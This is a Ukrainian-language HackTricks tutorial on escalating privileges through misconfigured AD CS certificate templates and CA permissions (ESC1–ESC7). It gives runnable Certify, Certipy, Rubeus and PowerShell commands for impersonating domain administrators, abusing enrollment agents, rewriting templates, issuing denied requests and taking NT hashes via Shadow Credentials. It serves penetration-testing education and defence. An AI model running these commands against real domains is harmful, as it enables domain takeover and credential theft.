# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>Ескалація привілеїв у домені AD CS

{{#include ../../../banners/hacktricks-training.md}}


**Це короткий огляд розділів дописів, присвячених методам ескалації:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Неправильно налаштовані шаблони сертифікатів — ESC1

### <span class="translation-source-anchor" id="explanation"></span>Пояснення

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Пояснення неправильно налаштованих шаблонів сертифікатів — ESC1

- **Корпоративний центр сертифікації надає користувачам із низькими привілеями права на реєстрацію.**
- **Схвалення керівника не потрібне.**
- **Підписи уповноважених осіб не потрібні.**
- **Дескриптори безпеки шаблонів сертифікатів надто дозвільні, що дає користувачам із низькими привілеями змогу отримувати права на реєстрацію.**
- **Шаблони сертифікатів налаштовані так, щоб визначати EKU, які дають змогу автентифікуватися:**
  - До них належать ідентифікатори розширеного використання ключа (EKU), як-от автентифікація клієнта (OID 1.3.6.1.5.5.7.3.2), автентифікація клієнта PKINIT (1.3.6.1.5.2.3.4), вхід за допомогою смарт-картки (OID 1.3.6.1.4.1.311.20.2.2), будь-яке призначення (OID 2.5.29.37.0) або відсутність EKU (SubCA).
- **Шаблон дає змогу запитувачам додавати subjectAltName до запиту на підпис сертифіката (CSR):**
  - Якщо subjectAltName (SAN) зазначено в сертифікаті, Active Directory (AD) надає йому пріоритет під час перевірки особи. Це означає, що, зазначивши SAN у CSR, можна запросити сертифікат для видавання себе за будь-якого користувача (наприклад, адміністратора домену). Можливість запитувача зазначити SAN визначається у властивості об’єкта AD шаблону сертифіката `mspki-certificate-name-flag`. Ця властивість є бітовою маскою, і наявність прапорця `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` дає запитувачу змогу зазначати SAN.

> [!CAUTION]
> Ці параметри вказують на потенційний шаблон ESC1, але самі по собі не підтверджують можливість видати себе за іншу особу. Переконайтеся, що цільовий суб’єкт може зареєструватися в центрі сертифікації, який публікує шаблон, що реєстрацію в цьому центрі дозволено, а виданий сертифікат відповідає правилам суворого зіставлення SID кінцевої точки автентифікації. Поточні виправлені KDC можуть відхилити запитаний UPN, якщо SID сертифіката не збігається з SID цільового об’єкта; див. [рекомендації Microsoft щодо зіставлення сертифікатів](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Права на реєстрацію, надані **Domain Computers** , можуть зробити підготовлений обліковий запис комп’ютера придатним для реєстрації, навіть якщо початковий користувач цього зробити не може. Окремо оцініть права суб’єкта-комп’ютера. Перш ніж надсилати запит, перевірте `msPKI-Minimal-Key-Size`: шаблон, що вимагає ключ RSA довжиною 4096 біт, відхилить стандартний ключ клієнта довжиною 2048 біт. SID цільового об’єкта, зазначений у запиті, може усунути невідповідність SID лише тоді, коли центр сертифікації та KDC приймають отриманий сертифікат і його зіставлення; самі прапорці шаблону чи запис ACE з правом Enroll цього не доводять.

Цю функцію іноді вмикають для підтримки автоматичного створення сертифікатів HTTPS або сертифікатів для вузлів продуктами чи службами розгортання, або через недостатнє розуміння її призначення.

Зазначається, що створення сертифіката з цією опцією викликає попередження, чого не відбувається, коли наявний шаблон сертифіката (наприклад, шаблон `WebServer`, у якому ввімкнено `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`) дублюють, а потім змінюють, додаючи OID автентифікації.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Зловживання

Щоб **знайти вразливі шаблони сертифікатів** , можна виконати:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Щоб **скористатися цією вразливістю для видавання себе за адміністратора** , можна виконати:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Потім можна перетворити згенерований **сертифікат у формат `.pfx`** і знову використати його для **автентифікації за допомогою Rubeus або certipy** :<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Для створення PFX можна використовувати двійкові файли Windows «Certreq.exe» і «Certutil.exe»: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

Перелік шаблонів сертифікатів у схемі конфігурації лісу AD, зокрема тих, для яких не потрібні схвалення чи підписи, які мають EKU автентифікації клієнта або входу за допомогою смарт-картки, і в яких увімкнено прапорець `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`, можна отримати, виконавши наведений нижче LDAP-запит:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Неправильно налаштовані шаблони сертифікатів — ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Пояснення

Другий сценарій зловживання є варіацією першого:

1. Корпоративний центр сертифікації надає користувачам із низькими привілеями право на реєстрацію.
2. Вимогу схвалення керівника вимкнено.
3. Вимогу щодо підписів уповноважених осіб не встановлено.
4. Надто дозвільний дескриптор безпеки шаблону сертифіката надає користувачам із низькими привілеями право реєструвати сертифікати.
5. **У шаблоні сертифіката визначено EKU «Будь-яке призначення» або не визначено EKU.**

**EKU «Будь-яке призначення»** дає змогу зловмиснику отримати сертифікат для **будь-якої мети**, зокрема автентифікації клієнта, автентифікації сервера, підписування коду тощо. Для експлуатації цього сценарію можна застосувати ту саму **техніку, що й для ESC3** .

Сертифікатами **без EKU**, які діють як сертифікати підпорядкованого центру сертифікації, можна скористатися **для будь-якої мети** , а також **для підписування нових сертифікатів**. Тож зловмисник може вказувати довільні EKU або поля в нових сертифікатах, використовуючи сертифікат підпорядкованого центру сертифікації.

Однак нові сертифікати, створені для **автентифікації в домені** , не працюватимуть, якщо підпорядкований центр сертифікації не є довіреним для об’єкта **`NTAuthCertificates`** , що є налаштуванням за замовчуванням. Попри це, зловмисник усе ще може створювати **нові сертифікати з будь-якими EKU** та довільними значеннями сертифіката. Їх потенційно можна **використовувати зі зловмисною метою** у широкому спектрі випадків (наприклад, для підписування коду, автентифікації сервера тощо), що може мати значні наслідки для інших програм у мережі, таких як SAML, AD FS або IPSec.<sup>[[6]](#references)</sup>

Щоб перелічити шаблони, що відповідають цьому сценарію, у схемі конфігурації лісу AD, можна виконати такий LDAP-запит:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Неправильно налаштовані шаблони агента реєстрації — ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Пояснення

Цей сценарій схожий на перший і другий, але передбачає **зловживання** **іншим EKU** (Certificate Request Agent) і **двома різними шаблонами** (отже, має два набори вимог),

**EKU Certificate Request Agent** (OID 1.3.6.1.4.1.311.20.2.1), який у документації Microsoft називається **Enrollment Agent** , дає принципалу змогу **отримати** **сертифікат** **від імені іншого користувача**.

**«Агент реєстрації»** отримує сертифікат за таким **шаблоном** , а потім використовує отриманий **сертифікат, щоб спільно підписати CSR від імені іншого користувача**. Потім він **надсилає** **спільно підписаний CSR** до CA та подає запит на сертифікат за **шаблоном** , який **дозволяє «реєстрацію від імені іншого користувача»**, а CA повертає **сертифікат, що належить «іншому» користувачеві**.<sup>[[6]](#references)</sup>

**Вимоги 1:**

- Корпоративний центр сертифікації надає користувачам із низькими привілеями права на реєстрацію.
- Вимогу щодо схвалення керівником не встановлено.
- Вимога щодо авторизованих підписів відсутня.
- Дескриптор безпеки шаблону сертифіката надто дозвільний: він надає користувачам із низькими привілеями права на реєстрацію.
- Шаблон сертифіката містить EKU Certificate Request Agent, що дає змогу запитувати сертифікати за іншими шаблонами від імені інших принципалів.

**Вимоги 2:**

- Корпоративний центр сертифікації надає користувачам із низькими привілеями права на реєстрацію.
- Схвалення керівника обходиться.
- Цільовий шаблон версії 1 може приймати агента реєстрації без новіших детальних засобів керування політикою видачі; для шаблону версії 2 або новішої оцінюйте вимоги до видачі сертифікатів, визначені політикою застосування, та авторизовані підписи, а не виключайте шаблон лише через його версію.
- EKU, визначений у шаблоні сертифіката, дозволяє автентифікацію в домені.
- Обмеження для агентів реєстрації не застосовуються на CA.

Цільовий шаблон також має бути опублікований вибраним CA, дозволяти цільовому обліковому запису реєстрацію та підтримувати передбачене використання для автентифікації в домені. Перевірте обов’язкові атрибути subject/SAN для цього облікового запису; наприклад, шаблон, який формує subject з адреси електронної пошти з AD, не може видати сертифікат для облікового запису без потрібного значення `mail`. Самого сертифіката агента недостатньо, щоб виконати ці вимоги цільового шаблону.

### <span class="translation-source-anchor" id="abuse-1"></span>Зловживання

Для зловживання цим сценарієм можна скористатися [**Certify**](https://github.com/GhostPack/Certify) або [**Certipy**](https://github.com/ly4k/Certipy):<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

Корпоративні центри сертифікації можуть обмежувати коло **користувачів** , яким дозволено **отримувати** **сертифікат агента реєстрації**, шаблони, за якими агентам реєстрації дозволено **подавати запити** , а також **облікові записи** , від імені яких агент реєстрації може діяти. Це виконується шляхом відкриття оснастки `certsrc.msc` **snap-in**, **клацання правою кнопкою миші на CA**, **вибору «Властивості»**, а потім **переходу** на вкладку «Агенти реєстрації».

Однак зазначається, що **типовим** параметром для CA є «**Не обмежувати агентів реєстрації**». Коли адміністратори вмикають обмеження для агентів реєстрації, установлюючи параметр «Обмежувати агентів реєстрації», типова конфігурація все одно залишається надзвичайно дозвільною. Це надає **Everyone** доступ до реєстрації в усіх шаблонах від імені будь-кого.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>PoC-експлойти PowerShell лише для Windows від Certi-Bhai

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) демонструє ESC1 і ESC2/ESC3 без Certify або Certipy. Його скрипти створюють експортований ключ RSA довжиною 2048 біт за допомогою COM API `X509Enrollment`, формують запит PKCS#10, знаходять перший `pKIEnrollmentService` через LDAP і надсилають його за допомогою `CertificateAuthority.Request`, установлюють відповідь у `Cert:\CurrentUser\My` і експортують PFX у кодуванні Base64. Скрипт ESC1 додає до SAN UPN, вибраний зловмисником (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, значення `0xb`), тоді як скрипти ESC2/ESC3 використовують перший сертифікат для підпису запиту PKCS#7 від імені іншої особи.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Скрипти виводять Base64-представлення **PFX**, що містить закритий ключ, для безпосереднього використання з Rubeus. Не замінюйте його на `[Convert]::ToBase64String($cert.RawData)`: `RawData` кодує лише відкритий сертифікат і не може підписати запит PKINIT.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Уразливий контроль доступу до шаблонів сертифікатів — ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Пояснення**

**Дескриптор безпеки** для **шаблонів сертифікатів** визначає **дозволи** , які мають відповідні **суб’єкти AD** щодо шаблону.

Якщо **зловмисник** має необхідні **дозволи** , щоб **змінити** **шаблон** і **запровадити** будь-які **уразливі неправильні конфігурації** , описані в **попередніх розділах**, це може сприяти підвищенню привілеїв.

Серед важливих дозволів, що застосовуються до шаблонів сертифікатів:<sup>[[6]](#references)</sup>

- **Owner:** надає неявний контроль над об’єктом і дає змогу змінювати будь-які атрибути.
- **FullControl:** надає повні повноваження щодо об’єкта, зокрема можливість змінювати будь-які атрибути.
- **WriteOwner:** дає змогу змінити власника об’єкта на суб’єкта, контрольованого зловмисником.
- **WriteDacl:** дає змогу змінювати елементи керування доступом, потенційно надаючи зловмиснику дозвіл FullControl.
- **WriteProperty:** надає право редагувати будь-які властивості об’єкта.

Також перевірте DACL контейнера `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`. Відповідний ACE `CreateChild`, обмежений класом [`pKICertificateTemplate` класу](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c), або широкий повний контроль, може бути підставою для створення нового об’єкта шаблону. [У документації Microsoft](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) зазначено, що в контейнері зберігаються ці об’єкти шаблонів. Перш ніж визначати, чи можливе створення, перевірте відповідні ACE із забороною та успадкування. Створений шаблон сам по собі не видає сертифікат: центр сертифікації має його опублікувати, суб’єкт, який подає запит, повинен мати доступ до реєстрації, а сертифікат має відповідати потрібній ідентичності на кінцевій точці автентифікації.

### <span class="translation-source-anchor" id="abuse-2"></span>Зловживання

Щоб визначити суб’єктів із правами редагування шаблонів та інших об’єктів PKI, виконайте перелічення за допомогою Certify:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Приклад підвищення привілеїв, подібного до попереднього:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 — це ситуація, коли користувач має права запису для шаблону сертифіката. Наприклад, цим можна скористатися, щоб перезаписати конфігурацію шаблону сертифіката й зробити його вразливим до ESC1.

Шаблон, який дозволяє заявнику вказувати суб’єкта, але призначений лише для автентифікації сервера, сам по собі не є шаблоном для входу користувача. Маючи ефективні права керування шаблоном, зловмисник міг би змінити його EKU автентифікації або політики застосунків перед поданням запиту на сертифікат; [Microsoft документує призначення EKU Smartcard Logon для входу](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Переконайтеся, що центр сертифікації публікує змінений шаблон, заявник може зареєструватися, вимоги щодо схвалення та підпису виконано, а виданий сертифікат відповідає потрібному обліковому запису. Зокрема, [контролери домену з виправленнями в режимі повного примусового застосування (Full Enforcement)](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) відхиляють сертифікати без надійного зіставлення; додавання цільового UPN до запиту не дає змоги обійти цю вимогу.

Як бачимо з наведеного вище шляху, лише `JOHNPC` має ці привілеї, але наш користувач `JOHN` отримав нове ребро `AddKeyCredentialLink` до `JOHNPC`. Оскільки цей метод пов’язаний із сертифікатами, я також реалізував цю атаку, яка відома як [Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab).<sup>[[8]](#references)</sup> Ось короткий попередній огляд команди `shadow auto` у Certipy, призначеної для отримання NT-хешу жертви.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** може перезаписати конфігурацію шаблону сертифіката однією командою. За **замовчуванням** Certipy **перезапише** конфігурацію, щоб зробити її **вразливою до ESC1**. Також можна вказати параметр **`-save-old`, щоб зберегти стару конфігурацію**, що стане в пригоді для **відновлення** конфігурації після атаки.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Уразливий контроль доступу до об’єктів PKI — ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Пояснення

Розгалужена мережа взаємопов’язаних зв’язків на основі ACL, до якої входять різні об’єкти, а не лише шаблони сертифікатів і центр сертифікації, може вплинути на безпеку всієї системи AD CS. До об’єктів, які можуть суттєво впливати на безпеку, належать:

- Об’єкт комп’ютера AD сервера центру сертифікації, який може бути скомпрометований за допомогою таких механізмів, як S4U2Self або S4U2Proxy.
- Сервер RPC/DCOM центру сертифікації.
- Будь-який дочірній об’єкт AD або контейнер у межах певного шляху контейнерів `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Цей шлях включає, зокрема, такі контейнери й об’єкти, як контейнер шаблонів сертифікатів, контейнер центрів сертифікації, об’єкт NTAuthCertificates і контейнер служб реєстрації.

Безпека системи PKI може бути скомпрометована, якщо зловмисник із низькими привілеями зможе отримати контроль над будь-яким із цих критично важливих компонентів.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="editf_attributesubjectaltname2---esc6"></span>EDITF_ATTRIBUTESUBJECTALTNAME2 — ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Пояснення

У публікації [**CQure Academy**](https://cqureacademy.com/blog/enhanced-key-usage) також розглядається вплив прапорця **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , як його описує Microsoft. Якщо ввімкнути цю конфігурацію на центрі сертифікації (CA), до **альтернативного імені суб’єкта** для **будь-якого запиту** можна буде додавати **значення, визначені користувачем** , зокрема й до запитів, сформованих на основі Active Directory®. Отже, це дає **зловмиснику** змогу отримати сертифікат за допомогою **будь-якого шаблону** , налаштованого для **автентифікації** в домені, зокрема шаблонів, відкритих для отримання сертифікатів **непривілейованими** користувачами, як-от стандартного шаблону User. У результаті можна отримати сертифікат, який дасть зловмиснику змогу автентифікуватися як адміністратор домену або **будь-який інший активний обліковий запис** у домені.<sup>[[9]](#references)</sup>

**Примітка**: спосіб додавання **альтернативних імен** до запиту на підписування сертифіката (CSR) за допомогою аргументу `-attrib "SAN:"` у `certreq.exe` (так званих «пар ім’я-значення») **відрізняється** від способу використання SAN під час експлуатації ESC1. Різниця полягає в тому, **як саме інкапсульовано інформацію облікового запису**: в атрибуті сертифіката, а не в розширенні.

### <span class="translation-source-anchor" id="abuse-3"></span>Зловживання

Щоб перевірити, чи ввімкнено цей параметр, організації можуть скористатися такою командою з `certutil.exe`:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Ця операція фактично використовує **віддалений доступ до реєстру**, тому можна застосувати альтернативний спосіб:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Такі інструменти, як [**Certify**](https://github.com/GhostPack/Certify) і [**Certipy**](https://github.com/ly4k/Certipy), можуть виявити цю помилкову конфігурацію та скористатися нею:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Щоб змінити ці параметри, якщо у вас є права **адміністратора домену** або еквівалентні, виконайте таку команду з будь-якої робочої станції:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Щоб вимкнути цю конфігурацію у своєму середовищі, прапорець можна видалити так:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Після встановлення оновлень безпеки за травень 2022 року нові **сертифікати** міститимуть **розширення безпеки** з властивістю **`objectSid` запитувача**. Для ESC1 цей SID визначається на основі вказаного SAN. Натомість для **ESC6** SID відповідає **значенню `objectSid` запитувача**, а не SAN.\
> Для експлуатації ESC6 система має бути вразливою до ESC10 (слабкі зіставлення сертифікатів), де **SAN має пріоритет над новим розширенням безпеки**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Уразливий контроль доступу до центру сертифікації — ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Атака 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Пояснення

Доступ до центру сертифікації контролюється набором дозволів, які визначають дії CA. Переглянути ці дозволи можна в `certsrv.msc`: клацніть правою кнопкою миші центр сертифікації, виберіть «Властивості», а потім перейдіть на вкладку «Безпека». Крім того, дозволи можна перелічити за допомогою модуля PSPKI, виконавши, наприклад, такі команди:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Це дає змогу отримати уявлення про основні права, а саме **`ManageCA`** і **`ManageCertificates`**, що відповідають ролям «адміністратор центру сертифікації» та «менеджер сертифікатів» відповідно.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Зловживання

Наявність прав **`ManageCA`** для центру сертифікації дає змогу суб’єкту віддалено змінювати налаштування за допомогою PSPKI. Зокрема, можна перемкнути прапорець **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , щоб дозволити задавати SAN у будь-якому шаблоні; це критично важливий аспект підвищення привілеїв у домені.

Цей процес можна спростити за допомогою командлета PSPKI **Enable-PolicyModuleFlag** , який дає змогу вносити зміни без безпосередньої взаємодії з графічним інтерфейсом.

Наявність прав **`ManageCertificates`** дає змогу схвалювати запити, що очікують на розгляд, фактично обходячи захист «схвалення менеджером сертифікатів ЦС».

Для запиту, схвалення та завантаження сертифіката можна використати комбінацію модулів **Certify** і **PSPKI** :

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Атака 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Пояснення

> [!WARNING]
> У **попередній атаці** дозволи **`Manage CA`** використали, щоб **увімкнути** прапорець **EDITF_ATTRIBUTESUBJECTALTNAME2** і виконати **атаку ESC6**, але це не матиме жодного ефекту, доки службу ЦС (`CertSvc`) не буде перезапущено. Користувач, який має право доступу `Manage CA`, також може **перезапускати службу**. Однак це **не означає, що користувач може віддалено перезапустити службу**. Крім того, через оновлення безпеки за травень 2022 року **ESC6 може не працювати без додаткових налаштувань** у більшості середовищ із встановленими оновленнями.

Тому тут описано іншу атаку.

Perquisites:

- Лише дозвіл **`ManageCA`**
- Дозвіл **`Manage Certificates`** (його можна надати через **`ManageCA`**)
- Шаблон сертифіката **`SubCA`** має бути **увімкнено** (його можна увімкнути через **`ManageCA`**)

Ця методика ґрунтується на тому, що користувачі з правами доступу `Manage CA` _і_ `Manage Certificates` можуть **видавати відхилені запити на сертифікати**. Шаблон сертифіката **`SubCA`** **вразливий до ESC1**, але **заповнювати заявку за цим шаблоном можуть лише адміністратори** . Отже, **користувач** може **подати запит** на отримання сертифіката за шаблоном **`SubCA`** — його буде **відхилено** — але **згодом менеджер усе одно видасть сертифікат**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Зловживання

Ви можете **надати собі право доступу `Manage Certificates`** , додавши свого користувача як нового уповноваженого.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

Шаблон **`SubCA`** можна **увімкнути на ЦС** за допомогою параметра `-enable-template`. За замовчуванням шаблон `SubCA` увімкнено.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

Якщо ми виконали передумови для цієї атаки, можемо почати з **запиту сертифіката на основі шаблону `SubCA`**.

**У цьому запиті буде відмовлено**, але ми збережемо приватний ключ і запишемо ідентифікатор запиту.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

Маючи права **`Manage CA` та `Manage Certificates`**, ми можемо **видати сертифікат за відхиленим запитом** за допомогою команди `ca` та параметра `-issue-request <request ID>`.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

І нарешті, ми можемо **отримати виданий сертифікат** за допомогою команди `req` та параметра `-retrieve <request ID>`.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Атака 3 — зловживання розширенням Manage Certificates (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Пояснення

Окрім класичних способів зловживання ESC7 (увімкнення атрибутів EDITF або схвалення запитів, що очікують на розгляд), **Certify 2.0** виявила абсолютно новий примітив, для якого потрібна лише роль *Manage Certificates* (також відома як **Certificate Manager / Officer**) на корпоративному центрі сертифікації.<sup>[[3]](#references)</sup>

Метод RPC `ICertAdmin::SetExtension` може виконати будь-який суб’єкт із правом *Manage Certificates*.  Хоча раніше цей метод легітимні центри сертифікації використовували для оновлення розширень у **запитах, що очікують на розгляд** , зловмисник може скористатися ним, щоб **додати нестандартне розширення сертифіката** (наприклад, власний OID політики видачі сертифікатів, як-от `1.1.1.1`) до запиту, що очікує на схвалення.

Оскільки цільовий шаблон **не задає значення за замовчуванням для цього розширення**, центр сертифікації НЕ перезапише значення, контрольоване зловмисником, коли запит зрештою буде видано. Отже, виданий сертифікат міститиме вибране зловмисником розширення, яке може:

* Відповідати вимогам до політик застосунків / видачі інших вразливих шаблонів (що призведе до підвищення привілеїв).
* Додати EKU або політики, які надають сертифікату неочікувану довіру в сторонніх системах.

